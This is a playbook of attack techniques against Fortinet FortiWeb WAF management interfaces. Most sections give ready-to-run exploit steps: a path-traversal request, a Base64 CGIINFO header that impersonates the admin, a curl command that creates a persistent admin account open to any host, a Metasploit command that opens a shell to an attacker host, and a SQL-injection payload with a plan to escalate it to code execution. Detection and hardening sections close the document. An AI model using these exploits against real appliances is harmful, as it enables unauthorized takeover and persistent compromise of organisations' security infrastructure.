# Fortinet FortiWeb Field Playbook

Unauthenticated attack paths against FortiWeb management interfaces, plus chained post-auth RCE. All techniques target the appliance management plane.

## Target profile

| Item | Value |
|---|---|
| Appliance | Fortinet FortiWeb WAF |
| Primary advisory | FG-IR-25-910 / CVE-2025-64446 |
| Management entrypoints | `/cgi-bin/fwbcgi`, `/api/v2.0/cmdb/`, `/api/v2.0/cmd/`, `/logincheck`, `/ws/cli/open`, `/httpclirqst`, `/api/fabric/device/status` |
| Assumed access | Unauthenticated network reachability to the management interface (TCP/443 or TCP/80) |
| Note | Management plane must not be exposed to untrusted networks; all techniques below assume it is reachable |

### Affected builds quick reference

| CVE | Affected | Fixed |
|---|---|---|
| CVE-2025-64446 (auth bypass) | 7.0.x, 7.2.x, 7.4.x, 7.6.x, 8.0.x (8.0.2 returns 403) | 7.0.12 / 7.2.12 / 7.4.10 / 7.6.5 / 8.0.2 |
| CVE-2025-25257 (Fabric SQLi) | 7.0.0–7.0.10, 7.2.0–7.2.10, 7.4.0–7.4.7, 7.6.0–7.6.3 | 7.0.11 / 7.2.11 / 7.4.8 / 7.6.4 |
| CVE-2025-59719 (SAML sig bypass) | 7.4.0–7.4.9, 7.6.0–7.6.4, 8.0.0 | 7.4.10 / 7.6.5 / 8.0.1 |
| CVE-2025-58034 (cmd injection) | 7.0.0–7.0.11, 7.2.0–7.2.11, 7.4.0–7.4.10, 7.6.0–7.6.5, 8.0.0–8.0.1 | 7.0.12 / 7.2.12 / 7.4.11 / 7.6.6 / 8.0.2 |
| CVE-2026-24858 (SSO binding) | 7.4.0–7.4.11, 7.6.0–7.6.6, 8.0.0–8.0.3 | 7.4.12 / 7.6.7 / 8.0.4 |

---

## API-prefix path traversal to fwbcgi

**When to use:** First action against any FortiWeb management interface. Determines whether CVE-2025-64446 is present before spending effort on exploitation.

Preconditions: none beyond network reachability to the management listener.

1. Send a raw traversal request from a valid API prefix. Do not let the client normalize the path.

```
GET /api/v2.0/cmdb/system/admin/../../../../../cgi-bin/fwbcgi HTTP/1.1
Host:
```

2. Interpret status: HTTP 200 → likely vulnerable; HTTP 403 → patched build.

3. If step 1 is normalized by your tooling, use the encoded form with a POST and minimal JSON body. Some normalizers treat an encoded `?` differently.

```
curl -sk -X POST \
-H 'Content-Type: application/json' \
--data '{}' \
'https://<HOST>/api/v2.0/cmdb/system/admin%3F/../../../../../cgi-bin/fwbcgi'
```

4. Interpret step 3: HTTP 403 → fixed. JSON response with `results.errcode == -56` → traversal succeeded and you reached the authentication gate inside `fwbcgi`.

---

## Minimal-body validation bypass

**When to use:** Any request that has already reached `fwbcgi`; it removes the first gate before you attempt identity injection.

Preconditions: traversal from the previous technique resolved to `/cgi-bin/fwbcgi`.

1. Understand the gate: the dispatcher performs a permissive JSON check keyed by a per-path file under `/var/log/inputcheck/`. If that file is absent, the check passes immediately; if present, the body only needs to be valid JSON.

2. Send `{}` as the body. No other content is required in the common case.

```
curl -ik \
-H 'Content-Type: application/json' \
-X POST \
--data '{}' \
'https://<HOST>/api/v2.0/cmdb/system/admin/../../../../../cgi-bin/fwbcgi'
```

3. Record the observed result: `errcode -56` means the traversal and input gate both passed and only identity is missing.

---

## CGIINFO header identity impersonation

**When to use:** After the traversal and body gate are confirmed. This is the step that turns an unauthenticated request into an authenticated admin context.

Preconditions: traversal reached `fwbcgi`; `Content-Type: application/json` set; body is valid JSON.

1. The dispatcher reads the CGI environment variable `HTTP_CGIINFO`, which comes from the HTTP header `CGIINFO`, Base64-decodes it, parses the JSON, and copies attributes straight into the login context including the domain/VDOM.

2. Use these keys: `username`, `loginname`, `vdom`, `profname`.

3. Build the impersonation payload for the built-in admin:

```
{
"username": "admin",
"profname": "prof_admin",
"vdom": "root",
"loginname": "admin"
}
```

4. Base64 of the above (as used in the wild):

```
eyJ1c2VybmFtZSI6ICJhZG1pbiIsICJwcm9mbmFtZSI6ICJwcm9mX2FkbWluIiwgInZkb20iOiAicm9vdCIsICJsb2dpbm5hbWUiOiAiYWRtaW4ifQ==
```

5. Probe exposure with a traversal GET:

```
curl -ik 'https://<HOST>/api/v2.0/cmdb/system/admin/../../../../../cgi-bin/fwbcgi'
```

6. Create a persistent local admin by combining the header with a privileged backend action:

```
# Base64(JSON) for admin impersonation
B64='eyJ1c2VybmFtZSI6ICJhZG1pbiIsICJwcm9mbmFtZSI6ICJwcm9mX2FkbWluIiwgInZkb20iOiAicm9vdCIsICJsb2dpbm5hbWUiOiAiYWRtaW4ifQ=='

curl -ik \
-H "CGIINFO: $B64" \
-H 'Content-Type: application/json' \
-X POST \
--data '{"data":{"name":"watchTowr","access-profile":"prof_admin","access-profile_val":"0","trusthostv4":"0.0.0.0/0","trusthostv6":"::/0","type":"local-user","type_val":"0","password":"P@ssw0rd!"}}' \
'https://<HOST>/api/v2.0/cmdb/system/admin/../../../../../cgi-bin/fwbcgi'
```

7. The action schema is FortiWeb-internal; the example above creates a local admin with full privileges and trusted hosts `0.0.0.0/0` and `::/0`.

8. Persist: keep the created credentials. Use them to log in normally via `/logincheck` for any follow-on stage.

---

## Management CLI command execution (CVE-2025-58034)

**When to use:** Post-authentication, to convert management access into command execution. This is the primitive most likely to be chained with the auth bypass.

Preconditions: a working admin session or an admin identity from the `CGIINFO` technique. Affected builds only (see version table).

1. Pick the transport by major version.

| Version | CLI transport |
|---|---|
| 7.x / 8.x | WebSocket CLI at `/ws/cli/open` |
| 6.x | HTTP CLI bridge at `/httpclirqst` |

2. Prefer the automated path: the public Metasploit module `exploit/linux/http/fortinet_fortiweb_rce` performs a safe check first — 403 on patched builds, typically JSON `errcode -56` on exposed ones — then creates a local admin, logs in via `/logincheck`, and drives the management CLI to execute payloads.

```
msfconsole -q -x 'use exploit/linux/http/fortinet_fortiweb_rce; set RHOSTS <HOST>; set LHOST <ATTACKER_IP>; check; run'
```

3. For a manual chain, expect this order: create local admin through `fwbcgi` → log in at `/logincheck` → issue CLI commands over the version-appropriate transport.

4. Note: assume public exploit chains will immediately attempt to convert CVE-2025-64446 into shell access; test the auth bypass in the same run.

---

## Pre-auth Fabric Connector SQL injection (CVE-2025-25257)

**When to use:** When FortiWeb shows Fabric Connector endpoints or when the target is a build in the affected range but the traversal probe returned 403. Provides an alternate pre-auth path to RCE.

Preconditions: affected build (7.0.0–7.0.10, 7.2.0–7.2.10, 7.4.0–7.4.7, 7.6.0–7.6.3); management plane reachable; Fabric Connector API exposed.

1. Root cause: `get_fabric_user_by_token()` uses the `Authorization: Bearer` value directly in a SQL query. The value is parsed with `Bearer %128s`, so spaces terminate the payload.

2. Replace spaces with `/**/` comment sequences to keep the payload in one token.

3. Validate non-destructively with a time-based payload:

```
time curl -sk \
-H "Authorization: Bearer AAAAAA'/**/or/**/sleep(5)--/**/-'" \
'https://<HOST>/api/fabric/device/status'
```

4. Target surface: `/api/fabric/device/status` and other Fabric Connector endpoints on the management plane.

5. Weaponize in stages: SQLi → file write (`INTO OUTFILE`) → code execution, for example a Python `.pth` loader or a CGI dropper.

6. Hunt for artifacts under `/data/lib/python*/site-packages/` and `/data/var/waf/html/ROOT/cgi-bin/`.

---

## FortiCloud SSO signature bypass (CVE-2025-59719)

**When to use:** When FortiCloud SSO login is enabled on the appliance. Gives admin login with no credentials.

Preconditions: FortiCloud SSO login must be enabled — it auto-enables when the appliance was registered via the GUI unless the checkbox was unticked. Affected builds only (8.0.0, 7.6.0–7.6.4, 7.4.0–7.4.9).

1. Check whether FortiCloud SSO is configured for administrative login on the target.
2. If enabled and the build is affected, forge a FortiCloud SSO response — improper SAML signature verification is the flaw.
3. Log in as admin using the forged assertion.
4. Note: this path is independent of `fwbcgi`; no traversal is required.

---

## FortiCloud SSO account-binding bypass (CVE-2026-24858)

**When to use:** Different bug class from CVE-2025-59719. Requires an attacker-controlled FortiCloud account plus any registered Fortinet device, and the victim device must have FortiCloud SSO admin login enabled.

Preconditions: FortiCloud SSO admin login enabled on the victim appliance (not a factory default, but GUI registration can leave it on). Affected builds: 7.4.0–7.4.11, 7.6.0–7.6.6, 8.0.0–8.0.3.

1. Use any FortiCloud account and any registered Fortinet device as the starting point.
2. Abuse FortiCloud SSO to log in to other customers' devices where the same login path is enabled.
3. Note the vendor timeline: FortiCloud SSO was disabled on the FortiCloud side on 2026-01-26 and re-enabled on 2026-01-27 with vulnerable client versions blocked, so retry behavior can change mid-assessment.

---

## Detection hunting

**When to use:** During and after assessment, or for retrospective log review of a suspected-compromised appliance.

| Indicator | Location |
|---|---|
| Requests to `/cgi-bin/fwbcgi` via API-prefix paths containing `../` | web/proxy access logs; specifically `/api/v2.0/cmdb/system/admin%3F/../../../../../cgi-bin/fwbcgi` |
| Header `CGIINFO` carrying Base64 JSON with `username` / `loginname` / `vdom` / `profname` | request headers, reverse proxy logs |
| New local admin accounts | `/var/log/inputcheck/` per-path gate files; admin/config change logs |
| Fresh `/logincheck` session followed immediately by `/ws/cli/open` or `/httpclirqst` | session logs |
| Config changes or command execution shortly after `fwbcgi` access | CLI/audit logs |
| `Authorization` headers containing quotes, `/**/`, `sleep(`, `union` | Fabric Connector endpoint hits from internet IPs |
| Files in Python `site-packages` or CGI directories | `/data/lib/python*/site-packages/`, `/data/var/waf/html/ROOT/cgi-bin/` |
| Unexpected administrative logins via FortiCloud SSO on GUI-registered appliances | SSO/audit logs |

Fast triage: re-run the traversal probe. `200` means exposed; JSON with `errcode -56` means exposed; `403` means blocked.

---

## Hardening checklist

**When to use:** Reporting phase, or when the appliance cannot be upgraded immediately.

1. Upgrade exposed builds to fixed releases: 7.0.12 / 7.2.12 / 7.4.10 / 7.6.5 / 8.0.2 for CVE-2025-64446.
2. Patch adjacent management-plane bugs:
   - SQLi CVE-2025-25257 → 7.0.11 / 7.2.11 / 7.4.8 / 7.6.4
   - SSO signature bypass CVE-2025-59719 → 7.4.10 / 7.6.5 / 8.0.1
   - SSO account-binding bypass CVE-2026-24858 → 7.4.12 / 7.6.7 / 8.0.4
   - Command injection CVE-2025-58034 → 7.0.12 / 7.2.12 / 7.4.11 / 7.6.6 / 8.0.2
3. Until patched, keep the management plane off untrusted networks.
4. Add reverse-proxy/WAF rules to block:
   - Paths starting with `/api/` that contain `../cgi-bin/fwbcgi`
   - Any request carrying a `CGIINFO` header
   - Fabric Connector calls with SQL metacharacters in `Authorization`
5. Disable `Allow administrative login using FortiCloud SSO` unless explicitly required.
6. Alert on every indicator in the detection table.
